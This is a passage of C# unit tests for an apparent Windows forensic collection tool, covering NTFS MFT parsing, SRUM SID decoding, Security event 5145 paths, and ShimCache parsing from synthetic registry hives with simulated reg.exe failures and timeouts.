            if (q.Substring(1, q.Length - 2).IndexOf('"') >= 0) return false; // no inner quote remains
            return true;
        }

        private static bool FactTime_ToComparableUtc_aligns_local_and_utc_same_instant()
        {
            DateTime utc = new DateTime(2024, 6, 1, 12, 0, 0, DateTimeKind.Utc);
            // Same instant expressed as naive-local (how EventLog/Process/Activity facts arrive).
            DateTime localNaive = DateTime.SpecifyKind(utc.ToLocalTime(), DateTimeKind.Unspecified);
            DateTime a = FactStore.ToComparableUtc(utc);
            DateTime b = FactStore.ToComparableUtc(localNaive);
            return a == b && a.Kind == DateTimeKind.Utc;
        }

        private static bool FactStore_GetByTimeRange_matches_mixed_kind_same_instant()
        {
            var store = new FactStore();
            DateTime utcInstant = new DateTime(2024, 6, 1, 12, 0, 0, DateTimeKind.Utc);
            // Fact carries UTC kind (like MFT FromFileTimeUtc / ShellBags).
            var f = new Fact("id", utcInstant, "MFT", "Observed");
            f.EntityRefs.Add(new EntityRef("Path", "x"));
            store.Facts.Add(f);
            store.BuildEntityIndex();
            // Window expressed in naive-local time (like UI date pickers). Before the fix this
            // would be off by the host UTC offset and could miss the UTC-kind fact.
            DateTime localNaive = DateTime.SpecifyKind(utcInstant.ToLocalTime(), DateTimeKind.Unspecified);
            var hits = store.GetByTimeRange(localNaive.AddMinutes(-1), localNaive.AddMinutes(1));
            return hits.Count == 1;
        }

        private static bool SrumDecodeIdBlob_distinguishes_sid_from_utf16_text()
        {
            // Real SID S-1-5-18 (LocalSystem): rev=1, subAuthCount=1, authority=5, subAuth=18.
            byte[] sid = new byte[] { 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x05, 0x12, 0x00, 0x00, 0x00 };
            if (!string.Equals(SrumExporter.DecodeIdBlob(sid), "S-1-5-18", StringComparison.OrdinalIgnoreCase)) return false;

            // UTF-16 AppId text (2nd byte 0x00) must NOT be misread as a SID.
            byte[] text = Encoding.Unicode.GetBytes("C:\\app.exe");
            string t = SrumExporter.DecodeIdBlob(text);
            return t.IndexOf("C:\\app.exe", StringComparison.OrdinalIgnoreCase) >= 0
                && !t.StartsWith("S-", StringComparison.OrdinalIgnoreCase);
        }

        private static bool MftNormalizer_action_reflects_timestamp_source()
        {
            var entries = new List<IR_Collect.MFT.MftParser.MftEntry>();
            // Created invalid -> time falls back to Modified -> Action must be "Modified", not "Created".
            entries.Add(new IR_Collect.MFT.MftParser.MftEntry
            {
                RecordNumber = 5,
                FullPath = "\\Windows\\a.dll",
                Created = DateTime.MinValue,
                Modified = new DateTime(2024, 3, 1, 12, 0, 0)
            });
            // Created valid -> Action "Created".
            entries.Add(new IR_Collect.MFT.MftParser.MftEntry
            {
                RecordNumber = 6,
                FullPath = "\\Windows\\b.dll",
                Created = new DateTime(2024, 2, 1, 9, 0, 0),
                Modified = new DateTime(2024, 3, 1, 12, 0, 0)
            });
            var facts = MftNormalizer.ToFacts(entries, 10);
            if (facts.Count != 2) return false;
            var fb = facts[0];
            var ok = facts[1];
            return string.Equals(fb.Action, "Modified", StringComparison.Ordinal)
                && fb.FallbackUsed
                && fb.Time == new DateTime(2024, 3, 1, 12, 0, 0)
                && string.Equals(ok.Action, "Created", StringComparison.Ordinal);
        }

        private static bool EventLog_5145_composes_absolute_path_from_share_local_path()
        {
            string dir = CreateTempDir("IRCollectEvt5145Abs_");
            try
            {
                string csv = Path.Combine(dir, "Security_filtered.csv");
                WriteEventLogCsv(csv, new[]
                {
                    BuildEventLogRow(
                        "2026-04-08T10:02:00Z",
                        "5145",
                        "Microsoft-Windows-Security-Auditing",
                        "Share access checked.",
                        "SubjectUserName=bob | ShareName=\\\\server\\share | ShareLocalPath=C:\\Shares\\Team | RelativeTargetName=docs\\secret.txt")
                });
                List<Fact> facts = EventLogNormalizer.ToFacts(csv, "Security");
                if (facts.Count != 1) return false;
                Fact f = facts[0];
                return HasEntity(f, "Path", "C:\\Shares\\Team\\docs\\secret.txt") // composed absolute
                    && HasEntity(f, "Path", "docs\\secret.txt");                   // relative still present
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MftRunList_parses_valid_and_survives_truncation()
        {
            // NTFS run-list encoding: [header=(offSize<<4)|lenSize][length LE][offset LE]..., 0x00 terminates.
            // Two 1+1-byte runs (header 0x11) then terminator.
            byte[] good = new byte[] { 0x11, 0x10, 0x20, 0x11, 0x05, 0x03, 0x00 };
            var runs = IR_Collect.MFT.MftDumper.ParseRunList(good, 0, good.Length);
            if (runs == null || runs.Count != 2) return false;

            // Truncated: header claims 4+4 bytes but only 2 trailing bytes exist â€” must NOT throw.
            byte[] bad = new byte[] { 0x44, 0x01, 0x02 };
            var runs2 = IR_Collect.MFT.MftDumper.ParseRunList(bad, 0, bad.Length);
            if (runs2 == null || runs2.Count != 0) return false;

            // `end` past the buffer (attacker-influenced attribute length) is clamped, not over-read.
            var runs3 = IR_Collect.MFT.MftDumper.ParseRunList(good, 0, 9999);
            return runs3 != null && runs3.Count == 2;
        }

        private static bool MftFixup_restores_bytes_at_sector_boundaries()
        {
            // NTFS replaces the last 2 bytes of each 512-byte sector with the USN; the originals live in
            // the Update Sequence Array. After fixup those boundary bytes must hold the USA values.
            byte[] rec = new byte[1024];
            rec[0] = 0x46; rec[1] = 0x49; rec[2] = 0x4C; rec[3] = 0x45;   // "FILE"
            rec[0x04] = 0x30; rec[0x05] = 0x00;                            // usaOffset = 0x30
            rec[0x06] = 0x03; rec[0x07] = 0x00;                            // usaCount  = 3 (USN + 2 sectors)
            rec[0x30] = 0xAA; rec[0x31] = 0xBB;                            // USN signature word
            rec[0x32] = 0x11; rec[0x33] = 0x22;                            // USA[1] -> sector 1 original
            rec[0x34] = 0x33; rec[0x35] = 0x44;                            // USA[2] -> sector 2 original
            rec[510] = 0xAA; rec[511] = 0xBB;                              // sector 1 boundary (holds USN)
            rec[1022] = 0xAA; rec[1023] = 0xBB;                           // sector 2 boundary (holds USN)
            bool applied = IR_Collect.MFT.MftParser.ApplyUsnFixup(rec, 1024);
            return applied
                && rec[510] == 0x11 && rec[511] == 0x22
                && rec[1022] == 0x33 && rec[1023] == 0x44;
        }

        // Build a resident $FILE_NAME attribute carrying a name in the given namespace (1=Win32, 2=DOS).
        private static byte[] BuildFileNameAttr(string name, byte ns)
        {
            byte[] nameBytes = Encoding.Unicode.GetBytes(name);
            int contentLen = 0x42 + nameBytes.Length;
            int attrLen = 0x18 + contentLen;
            if (attrLen % 8 != 0) attrLen += 8 - (attrLen % 8);
            byte[] a = new byte[attrLen];
            BitConverter.GetBytes((uint)0x30).CopyTo(a, 0);                // type = $FILE_NAME
            BitConverter.GetBytes((uint)attrLen).CopyTo(a, 4);            // attribute length
            a[8] = 0;                                                      // resident
            BitConverter.GetBytes((uint)contentLen).CopyTo(a, 0x10);     // content length
            BitConverter.GetBytes((ushort)0x18).CopyTo(a, 0x14);         // content offset
            int c = 0x18;
            BitConverter.GetBytes((ulong)5).CopyTo(a, c + 0x00);         // parent ref (root)
            a[c + 0x40] = (byte)name.Length;                              // name length (chars)
            a[c + 0x41] = ns;                                             // namespace
            nameBytes.CopyTo(a, c + 0x42);
            return a;
        }

        private static byte[] BuildMftRecordWithAttrs(byte[][] attrs)
        {
            byte[] rec = new byte[1024];
            rec[0] = 0x46; rec[1] = 0x49; rec[2] = 0x4C; rec[3] = 0x45;   // "FILE"
            BitConverter.GetBytes((ushort)0x38).CopyTo(rec, 0x14);        // first attribute offset
            BitConverter.GetBytes((ushort)0x01).CopyTo(rec, 0x16);        // flags: InUse
            int off = 0x38;
            foreach (var at in attrs) { Array.Copy(at, 0, rec, off, at.Length); off += at.Length; }
            BitConverter.GetBytes((uint)0xFFFFFFFF).CopyTo(rec, off);     // attribute end marker
            return rec;
        }

        private static byte[] BuildAttributeListAttr(ulong extensionRecordNumber)
        {
            const int contentLength = 0x20;
            const int attributeLength = 0x38;
            byte[] attribute = new byte[attributeLength];
            BitConverter.GetBytes((uint)0x20).CopyTo(attribute, 0);
            BitConverter.GetBytes((uint)attributeLength).CopyTo(attribute, 4);
            BitConverter.GetBytes((uint)contentLength).CopyTo(attribute, 0x10);
            BitConverter.GetBytes((ushort)0x18).CopyTo(attribute, 0x14);
            int entry = 0x18;
            BitConverter.GetBytes((uint)0x30).CopyTo(attribute, entry);
            BitConverter.GetBytes((ushort)contentLength).CopyTo(attribute, entry + 4);
            BitConverter.GetBytes(extensionRecordNumber).CopyTo(attribute, entry + 0x10);
            return attribute;
        }

        private static bool MftParser_prefers_win32_long_name_over_dos_short_name()
        {
            byte[] dos = BuildFileNameAttr("TEST~1.TXT", 2);
            byte[] win = BuildFileNameAttr("testfile.txt", 1);
            // DOS first then Win32: the Win32 long name must still win (not the last attribute).
            var e1 = IR_Collect.MFT.MftParser.ParseRecord(BuildMftRecordWithAttrs(new[] { dos, win }), 7);
            if (e1 == null || !string.Equals(e1.FileName, "testfile.txt", StringComparison.Ordinal)) return false;
            // Win32 first then DOS: still the Win32 long name.
            var e2 = IR_Collect.MFT.MftParser.ParseRecord(BuildMftRecordWithAttrs(new[] { win, dos }), 7);
            return e2 != null && string.Equals(e2.FileName, "testfile.txt", StringComparison.Ordinal);
        }

        private static bool MftParser_follows_resident_attribute_list_file_name_extension()
        {
            string dir = CreateTempDir("IRCollectMftAttributeList_");
            try
            {
                string path = Path.Combine(dir, "$MFT");
                byte[] image = new byte[9 * 1024];
                byte[] baseRecord = BuildMftRecordWithAttrs(new[]
                {
                    BuildFileNameAttr("LONGNA~1.TXT", 2),
                    BuildAttributeListAttr(((ulong)4 << 48) | 8)
                });
                byte[] extensionRecord = BuildMftRecordWithAttrs(new[]
                {
                    BuildFileNameAttr("LongNameFromExtension.txt", 1)
                });
                BitConverter.GetBytes((ushort)3).CopyTo(baseRecord, 0x10);
                BitConverter.GetBytes((ushort)4).CopyTo(extensionRecord, 0x10);
                BitConverter.GetBytes(((ulong)3 << 48) | 7).CopyTo(extensionRecord, 0x20);
                Array.Copy(baseRecord, 0, image, 7 * 1024, 1024);
                Array.Copy(extensionRecord, 0, image, 8 * 1024, 1024);
                File.WriteAllBytes(path, image);

                IR_Collect.MFT.MftParser.ParseResult parsed =
                    IR_Collect.MFT.MftParser.ParseWithDiagnostics(path, 16);
                IR_Collect.MFT.MftParser.MftEntry entry = parsed.Entries.FirstOrDefault(x => x.RecordNumber == 7);
                if (entry == null ||
                    !string.Equals(entry.FileName, "LongNameFromExtension.txt", StringComparison.Ordinal))
                    return false;

                byte[] staleBase = BuildMftRecordWithAttrs(new[]
                {
                    BuildFileNameAttr("LONGNA~1.TXT", 2),
                    BuildAttributeListAttr(((ulong)5 << 48) | 8)
                });
                BitConverter.GetBytes((ushort)3).CopyTo(staleBase, 0x10);
                Array.Copy(staleBase, 0, image, 7 * 1024, 1024);
                File.WriteAllBytes(path, image);
                parsed = IR_Collect.MFT.MftParser.ParseWithDiagnostics(path, 16);
                entry = parsed.Entries.FirstOrDefault(x => x.RecordNumber == 7);
                return entry != null && string.Equals(entry.FileName, "LONGNA~1.TXT", StringComparison.Ordinal);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        // Build one Win10 ("10ts") AppCompatCache value: a header whose first DWORD points at the
        // single entry, then a structured entry carrying a UTF-16 path and a FILETIME.
        private static byte[] BuildWin10ShimValue(string path, DateTime lastModifiedUtc)
        {
            byte[] pathBytes = Encoding.Unicode.GetBytes(path);
            int entryDataSize = 2 + pathBytes.Length + 8 + 4;   // pathSize + path + FILETIME + dataSize(0)
            const int headerSize = 0x30;
            byte[] v = new byte[headerSize + 12 + entryDataSize];
            BitConverter.GetBytes(headerSize).CopyTo(v, 0);     // header DWORD == offset to first entry

            int o = headerSize;
            v[o] = 0x31; v[o + 1] = 0x30; v[o + 2] = 0x74; v[o + 3] = 0x73; // "10ts"
            // o+4..o+7 unknown/seq = 0
            BitConverter.GetBytes(entryDataSize).CopyTo(v, o + 8);
            BitConverter.GetBytes((ushort)pathBytes.Length).CopyTo(v, o + 12);
            pathBytes.CopyTo(v, o + 14);
            int p = o + 14 + pathBytes.Length;
            BitConverter.GetBytes(lastModifiedUtc.ToFileTimeUtc()).CopyTo(v, p);
            // trailing dataSize DWORD stays 0
            return v;
        }


        private static byte[] BuildLegacyShimValue(bool win7, bool x64)
        {
            int header = win7 ? 128 : 8, stride = win7 ? (x64 ? 48 : 32) : (x64 ? 32 : 24);
            string[] paths = { @"\??\C:\Windows\a.exe", @"C:\Windows\b.exe", @"\??\UNC\server\share\c.exe" };
            using (var stream = new MemoryStream())
            using (var writer = new BinaryWriter(stream))
            {
                writer.Write(win7 ? 0xBADC0FEEu : 0xBADC0FFEu);
                writer.Write(3);
                stream.SetLength(header + stride * 3);
                for (int i = 0; i < 3; i++)
                {
                    byte[] path = Encoding.Unicode.GetBytes(paths[i]);
                    long offset = stream.Length;
                    stream.Position = offset; writer.Write(path);
                    stream.Position = header + i * stride;
                    writer.Write((ushort)path.Length); writer.Write((ushort)path.Length);
                    if (x64) { writer.Write(0); writer.Write((ulong)offset); }
                    else writer.Write((uint)offset);
                    writer.Write(i == 1 ? 0L : new DateTime(2025, 3, 14, 9, 30, 0, DateTimeKind.Utc).ToFileTimeUtc());
                    writer.Write(i == 0 ? 2u : 0u);
                }
                return stream.ToArray();
            }
        }

        private static string ShimEvidenceHashes(string path)
        {
            using (var sha = System.Security.Cryptography.SHA256.Create())
                return string.Join("|", new[] { path, path + ".LOG1" }.Where(File.Exists)
                    .Select(file => BitConverter.ToString(sha.ComputeHash(File.ReadAllBytes(file)))));
        }

        private static bool CheckShimRecovery(string scenario, string path, SyntheticRegfBuilder builder)
        {
            builder.PrimarySequence = 11;
            builder.SecondarySequence = 10;
            builder.WriteTo(path);
            if (scenario == "old_refused_log")
                Directory.CreateDirectory(path + ".LOG"); // refused by the companion probe, never followed
            else
                File.WriteAllBytes(path + (scenario == "old_single" ? ".LOG" : ".LOG1"), SyntheticRegfLogBuilder.BuildOldFormatLog(10, 1, true));
            string copyDir = null;
            int attempts = 0;
            const string label = @"HKLM\SYSTEM\ControlSet002\Control\Session Manager\AppCompatCache";
            ShimCacheParser.FailRegForTest = () => attempts++;
            if (scenario == "old_after_start")
            {
                // reg.exe starts, then the wait throws: the outcome is unknown, so unload is attempted and the copy kept.
                ShimCacheParser.FailRegForTest = null;
                ShimCacheParser.ThrowAfterStartForTest = true;
                ShimCacheParser.ConfigureRegForTest = psi =>
                {
                    bool load = psi.Arguments.StartsWith("load ");
                    if (load) copyDir = Path.GetDirectoryName(psi.Arguments.Split('"')[3]);
                    attempts += load ? 1 : 10;
                    psi.FileName = Path.Combine(Environment.SystemDirectory, "cmd.exe");
                    psi.Arguments = "/d /c exit 0";
                    return 5000;
                };
            }
            if (scenario == "timeout")
            {
                ShimCacheParser.FailRegForTest = null;
                ShimCacheParser.ConfigureRegForTest = psi =>
                {
                    bool load = psi.Arguments.StartsWith("load ");
                    if (load) copyDir = Path.GetDirectoryName(psi.Arguments.Split('"')[3]);
                    attempts += load ? 1 : 10;
                    psi.FileName = Path.Combine(Environment.SystemDirectory, "cmd.exe");
                    psi.Arguments = load ? "/d /c for /L %i in (1,1,2147483647) do @rem wait" : "/d /c exit 0";
                    return load ? 50 : 5000;
                };
            }
            if (scenario == "old_warning" || scenario == "old_success" || scenario == "old_placeholder" || scenario == "old_cleanup")
                ShimCacheParser.MountForTest = mounted =>
                {
                    attempts++;
                    if (scenario == "old_success")
                    {
                        foreach (string file in new[] { @"C:\one.exe", @"C:\two.exe" })
                            mounted.Entries.Add(new ShimCacheEntryRecord { Path = file, RegistryPath = label });
                    }
                    else
                    {
                        mounted.FallbackUsed = true;
                        mounted.ParserNotes.Add("mounted parser detail");
                        if (scenario == "old_placeholder")
                            mounted.Entries.Add(new ShimCacheEntryRecord { Path = "" });
                        else
                            mounted.OperationalNotes.Add("reg unload failed; test");
                    }
                    return mounted;
                };
            ShimCacheParseResult result;
            try { result = ShimCacheParser.ParseFromHiveFile(path); }
            finally { ShimCacheParser.ThrowAfterStartForTest = false; }
            string notes = string.Join(" ", result.ParserNotes);
            if (scenario == "old_after_start")
            {
                bool kept = copyDir != null && Directory.Exists(copyDir);
                if (copyDir != null) TryDeleteDir(copyDir);
                return attempts == 11 && kept && !result.RegLoadFailed && result.RecoveryFailed &&
                    notes.Contains("reg load outcome unknown") && notes.Contains("reg unload failed") &&
                    result.Entries.Single().Path == @"C:\Temp\shim.exe";
            }
            if (scenario == "old_missing_warning")
            {
                var warnings = new List<string>();
                RawArtifactCsvDeriver.DeriveInto(Path.GetDirectoryName(path), warnings);
                return result.Entries.Count == 0 && result.RecoveryFailed &&
                    warnings.Any(w => w.Contains("no ShimCache entries parsed") && w.Contains("value missing or empty") && w.Contains("reg load recovery failed"));
            }
            if (scenario == "timeout")
                return attempts == 1 && copyDir != null && !Directory.Exists(copyDir) && !result.RegLoadFailed &&
                    notes.Contains("reg load timed out") && !notes.Contains("reg unload failed") && !notes.Contains("(admin?)");
            if (scenario == "old_single" || scenario == "old_refused_log")
                return attempts == 1 && result.RegLoadFailed && result.RecoveryFailed && result.Entries.Single().Path == @"C:\Temp\shim.exe";
            if (scenario == "old_rows_warning")
            {
                var warnings = new List<string>();
                RawArtifactCsvDeriver.DeriveInto(Path.GetDirectoryName(path), warnings);
                return result.Entries.Count == 1 && result.RecoveryFailed &&
                    warnings.Any(w => w.Contains("ShimCache rows come from the offline SYSTEM reader after incomplete transaction-log replay") && w.Contains("elevation may be required"));
            }
            if (scenario == "old_warning")
            {
                var warnings = new List<string>();
                RawArtifactCsvDeriver.DeriveInto(Path.GetDirectoryName(path), warnings);
                return result.Entries.Count == 0 && warnings.Contains("Raw-artifact derive: reg unload failed; test");
            }
            if (attempts != 1) return false;
            if (scenario == "old_success")
                return !result.FallbackUsed && result.Entries.Count == 2 && result.Entries.All(e => e.RegistryPath == label) &&
                    result.ParserNotes.Count == 1 && notes.StartsWith("Offline SYSTEM reader") && !notes.Contains("assumed") && !notes.Contains("Dirty SYSTEM hive");
            if (!notes.Contains("reg load recovery failed") || notes.Contains("mounted parser detail")) return false;
            if (scenario == "old_cleanup" || scenario == "old_placeholder")
                return !result.RegLoadFailed && !result.FallbackUsed && result.Entries.Single().Path == @"C:\Temp\shim.exe" &&
                    (scenario != "old_cleanup" || notes.Contains("reg unload failed"));
            return result.RegLoadFailed && result.ParserNotes[0].Contains(scenario == "old_string" ? "unexpected type" :
                scenario == "old_key" ? "key not found" : "value missing or empty");
        }

        private static bool CheckOfflineShim(string scenario)
        {
            string dir = CreateTempDir("IRCollectShim_");
            int calls = 0;
            ShimCacheParser.FailRegForTest = () => calls++;
            try
            {
                string path = Path.Combine(dir, "SYSTEM");
                var builder = new SyntheticRegfBuilder();
                if (scenario == "pressure")
                {
                    ShimCacheParser.FailRegForTest = null;
                    ShimCacheParser.ConfigureRegForTest = psi =>
                    {
                        psi.FileName = Path.Combine(Environment.SystemDirectory, "cmd.exe");
                        psi.Arguments = "/d /c for /L %i in (1,1,5000) do @(echo 01234567890123456789 & echo 01234567890123456789 1>&2)";
                        return 15000;
                    };
                    string error;
                    bool timeout;
                    return ShimCacheParser.RunReg("load", out error, out timeout) && !timeout && error.Length > 65536;
                }
                if (scenario == "start_failure")
                {
                    File.WriteAllText(path, "garbage");
                    ShimCacheParser.FailRegForTest = null;
                    ShimCacheParser.ConfigureRegForTest = psi => { psi.FileName = path + ".missing.exe"; return 5000; };
                    var failed = ShimCacheParser.ParseFromHiveFile(path);
                    var warnings = new List<string>();
                    RawArtifactCsvDeriver.DeriveInto(dir, warnings);
                    return !failed.RegLoadFailed && failed.ParserNotes[0].StartsWith("reg.exe could not be run:") &&
                        warnings.Any(w => w.Contains("reg.exe could not be run") && !w.Contains("elevation"));
                }
                if (scenario == "finish")
                {
                    var empty = new ShimCacheParseResult();
                    empty.ParserNotes.Add("specific");
                    return ShimCacheParser.FinishHiveParse(empty).ParserNotes.SequenceEqual(
                        new[] { "specific", "ShimCache hive parse produced no entry-level rows." });
                }
                if (scenario == "sparse") File.WriteAllBytes(path + ".idx", new byte[0]);
                if (scenario == "short_dword" || scenario == "long_dword")
                {
                    var current = SyntheticRegfValue.Dword("Current", 2);
                    current.Data = new byte[scenario == "short_dword" ? 3 : 8];
                    current.Data[0] = 2;
                    builder.Root.AddSubkey("Select").AddValue(current);
                }
                bool second = scenario == "sparse" || scenario == "current2" || scenario == "dirty";
                if (scenario == "zero" || scenario == "thousand" || scenario == "isolation")
                    builder.Root.AddSubkey("Select").AddValue(SyntheticRegfValue.Dword("Current", scenario == "thousand" ? 1000u : 0u));
                if (scenario == "big_endian")
                    builder.Root.AddSubkey("Select").AddValue(SyntheticRegfValue.DwordBE("Current", 2));
                builder.CorruptChecksum = scenario == "checksum";
                SyntheticRegfValue cache = null;
                if (second) builder.Root.AddSubkey("Select").AddValue(SyntheticRegfValue.Dword("Current", 2));
                string key = (second ? "ControlSet002" : "ControlSet001") + @"\Control\Session Manager\AppCompatCache";
                bool legacy = scenario == "missing_select";
                byte[] bytes = legacy ? BuildLegacyShimValue(true, true) :
                    BuildWin10ShimValue(@"C:\Temp\shim.exe", new DateTime(2025, 1, 1, 0, 0, 0, DateTimeKind.Utc));
                if (scenario == "big_data")
                {
                    // Path begins at 16334, crossing the segment boundary at 16344.
                    var segmented = new byte[16320 + bytes.Length - 48];
                    BitConverter.GetBytes(16320).CopyTo(segmented, 0);
                    Array.Copy(bytes, 48, segmented, 16320, bytes.Length - 48);
                    bytes = segmented;
                }
                if (scenario == "oversize" || scenario == "isolation") bytes = new byte[1048577];
                if (scenario == "empty") bytes = new byte[0];
                if (scenario == "dirty" || scenario == "replay" || scenario == "old_log")
                {
                    builder.PrimarySequence = 11;
                    builder.SecondarySequence = 10;
                }
                if (scenario != "missing_key" && scenario != "old_key")
                {
                    var leaf = builder.Root.EnsurePath(key);
                    if (scenario != "missing_value" && scenario != "old_missing" && scenario != "old_warning" && scenario != "old_missing_warning")
                    {
                        cache = SyntheticRegfValue.Binary("AppCompatCache", bytes);
                        if (scenario == "none") cache.Type = IR_Collect.Utils.Regf.RegfValueType.None;
                        if (scenario == "unknown") cache.Type = (IR_Collect.Utils.Regf.RegfValueType)99;
                        if (scenario == "string" || scenario == "old_string") cache.Type = IR_Collect.Utils.Regf.RegfValueType.Sz;
                        leaf.AddValue(cache);
                        if (scenario == "replay")
                        {
                            var after = builder.Build();
                            cache.Data = new byte[bytes.Length];
                            var entry = SyntheticRegfLogBuilder.DiffHivesToEntry(10, builder.Build(), after);
                            File.WriteAllBytes(path + ".LOG1", SyntheticRegfLogBuilder.BuildNewFormatLog(10, entry));
                        }
                    }
                }
                if (scenario == "timeout" || (scenario.StartsWith("old_") && scenario != "old_log"))
                    return CheckShimRecovery(scenario, path, builder);
                if (scenario == "garbage") File.WriteAllText(path, "garbage");
                else if (scenario.StartsWith("corrupt_", StringComparison.Ordinal))
                {
                    bool values = scenario == "corrupt_values";
                    var target = values ? builder.Root.EnsurePath(key) :
                        scenario == "corrupt_select" ? builder.Root : builder.Root.EnsurePath("ControlSet001");
                    var hive = builder.Build();
                    int offset = 4100 + (int)target.WrittenOffset + (values ? 0x28 : 0x1c);
                    BitConverter.GetBytes(uint.MaxValue).CopyTo(hive, offset);
                    File.WriteAllBytes(path, hive);
                }
                else builder.WriteTo(path);
                if (scenario == "junction")
                {
                    string link = dir + "_link";
                    if (!TryRunMklink("/J \"" + link + "\" \"" + dir + "\"")) return false;
                    try
                    {
                        var refused = ShimCacheParser.ParseFromHiveFile(Path.Combine(link, "SYSTEM"));
                        return calls == 0 && refused.FallbackUsed && !refused.RegLoadFailed && refused.Entries.Count == 0 &&
                            refused.ParserNotes[0].StartsWith("Hive not read: ") && refused.ParserNotes[0].EndsWith(" SYSTEM");
                    }
                    finally { Directory.Delete(link); }
                }

                if (scenario == "copy_failure")
                {
                    var warnings = new List<string>();
                    using (File.Open(path, FileMode.Open, FileAccess.Read, FileShare.None))
                        RawArtifactCsvDeriver.DeriveInto(dir, warnings);
                    return calls == 0 && warnings.Any(w => w.Contains("ShimCache") &&
                        w.Contains("Hive not read: ") && w.Contains("SYSTEM") && !w.Contains("elevation") && !w.Contains("trying reg load"));
                }
                if (scenario == "old_log")
                    File.WriteAllBytes(path + ".LOG1", SyntheticRegfLogBuilder.BuildOldFormatLog(10, 1, true));
                string before = ShimEvidenceHashes(path);
                if (scenario == "stopped")
                    IR_Collect.Utils.Regf.RegfStorage.OnBeforeReadRawForTest = (file, offset, count) =>
                    {
                        if (offset == 4100L + cache.WrittenDataOffset) throw new IOException("test read error");
                    };

                if (scenario == "throws") IR_Collect.Utils.Regf.RegfHive.OnTryOpenForTest = p => { throw new InvalidOperationException("test fault"); };
                ShimCacheParseResult result;
                try { result = ShimCacheParser.ParseFromHiveFile(path); }
                finally
                {
                    IR_Collect.Utils.Regf.RegfHive.OnTryOpenForTest = null;
                    IR_Collect.Utils.Regf.RegfStorage.OnBeforeReadRawForTest = null;
                }
                if (before != ShimEvidenceHashes(path)) return false;
                string notes = string.Join(" ", result.ParserNotes);
                if (scenario == "throws")
                    return calls == 1 && result.RegLoadFailed && result.Entries.Count == 0 &&
                        notes.Contains("failed (InvalidOperationException): test fault") && notes.Contains("reg load failed");
                if (scenario == "garbage" || scenario == "oversize")
                    return calls == 1 && result.RegLoadFailed && notes.Contains("reg load failed") &&
                        notes.Contains(scenario == "garbage" ? "open failed" : "could not read");
                if (scenario.StartsWith("corrupt_", StringComparison.Ordinal))
                    return calls == 1 && result.RegLoadFailed && notes.Contains("lookup incomplete");
                if (scenario == "isolation")
                    return calls == 1 && result.RegLoadFailed && result.ParserNotes.Count == 2 &&
                        !notes.Contains("assumed") && notes.Contains("could not read") && notes.Contains("reg load failed");
                if (scenario == "stopped")
                    return calls == 1 && result.RegLoadFailed && notes.Contains("hit read error");
                if (scenario == "old_log")
                {
                    if (calls != 1 || !result.RegLoadFailed || !notes.Contains("logs not applied") ||
                        !notes.Contains("reg load recovery failed")) return false;
                }
                else if (calls != 0) return false;
                if (scenario == "string")
                    return result.FallbackUsed && result.Entries.Count == 0 && notes.Contains("unexpected type Sz");
                if (scenario == "checksum" && !notes.Contains("checksum mismatch")) return false;
                if ((scenario == "zero" || scenario == "thousand" || scenario == "big_endian" || scenario == "short_dword" || scenario == "long_dword") && !notes.Contains("assumed ControlSet001")) return false;
                if (scenario == "sparse" && !result.ParserNotes.SequenceEqual(new[] { OfflineHiveCopy.SparseNote })) return false;
                if (scenario == "dirty" || scenario == "sparse")
                {
                    string csv = Path.Combine(dir, "shim.csv");
                    IR_Collect.Collectors.ExecutionArtifactCsvWriter.WriteShimCacheEntriesCsv(result, csv);
                    var rows = File.ReadAllLines(csv).Skip(1 + result.Entries.Count).ToArray();
                    if (scenario == "sparse" && !rows.Single().Contains(OfflineHiveCopy.SparseNote)) return false;
                    if (rows.Length == 0 || !rows.All(row => row.Contains(@"HKLM\SYSTEM\" + key))) return false;
                }
                if (scenario == "missing_value")
                {
                    var warnings = new List<string>();
                    RawArtifactCsvDeriver.DeriveInto(dir, warnings);
                    if (calls != 0 || !warnings.Any(w => w.Contains("ShimCache") && w.Contains("value missing or empty"))) return false;
                }
                if (scenario == "current2" && result.ParserNotes.Count != 0) return false;
                if (scenario == "missing_key")
                {
                    var warnings = new List<string>();
                    RawArtifactCsvDeriver.DeriveInto(dir, warnings);
                    return result.FallbackUsed && notes.Contains("key not found") && calls == 0 &&
                        warnings.Any(w => w.Contains("ShimCache") && w.Contains("key not found") && !w.Contains("elevation"));
                }
                if (scenario == "missing_value" || scenario == "empty")
                    return result.FallbackUsed && notes.Contains("value missing or empty");
                if (legacy && !notes.Contains("assumed ControlSet001")) return false;
                if (scenario == "dirty" && !notes.Contains("logs not applied")) return false;
                if (scenario == "replay" && !notes.Contains("logs applied")) return false;
                return !result.FallbackUsed && result.Entries.Count == (legacy ? 3 : 1) &&
                    result.Entries.All(e => e.RegistryPath == @"HKLM\SYSTEM\" + key) &&
                    (legacy || result.Entries[0].LastModifiedTime == "2025-01-01T00:00:00.0000000Z" && result.Entries[0].Path == @"C:\Temp\shim.exe");
            }
            finally
            {
                ShimCacheParser.FailRegForTest = null;
                ShimCacheParser.ConfigureRegForTest = null;
                ShimCacheParser.MountForTest = null;
                TryDeleteDir(dir);
            }
        }

        private static bool ShimCache_legacy_layouts_and_bounds()
        {
            foreach (bool win7 in new[] { true, false })
            foreach (bool x64 in new[] { true, false })
            {
                byte[] value = BuildLegacyShimValue(win7, x64);
                var r = ShimCacheParser.ParseValueBytesForTest("AppCompatCache", value);
                if (r.FallbackUsed || r.Entries.Count != 3) return false;
                for (int i = 0; i < 3; i++)
                    if (r.Entries[i].EntryIndex != i + 1 || r.Entries[i].DataHashPrefix.Length != 16) return false;
                if (r.Entries[0].Path != @"C:\Windows\a.exe" || r.Entries[0].FileName != "a.exe" ||
                    r.Entries[0].LastModifiedTime != "2025-03-14T09:30:00.0000000Z" ||
                    r.Entries[1].LastModifiedTime != "" || r.Entries[2].Path != @"\\server\share\c.exe" ||
                    r.Entries[0].ParserNote.Contains("Executed flag set") != win7 ||
                    r.Entries[1].ParserNote.Contains("Executed flag set")) return false;
                int header = win7 ? 128 : 8;
                for (int mode = 0; mode < 6; mode++)
                {
                    byte[] bad = (byte[])value.Clone();
                    if (mode == 0) Array.Copy(BitConverter.GetBytes(4096u), 0, bad, 4, 4);
                    if (mode == 1) Array.Copy(BitConverter.GetBytes(uint.MaxValue), 0, bad, header + (x64 ? 8 : 4), 4);
                    if (mode == 2) bad[header] |= 1;
                    if (mode == 3) { bad[header + 2] = 0; bad[header + 3] = 0; }
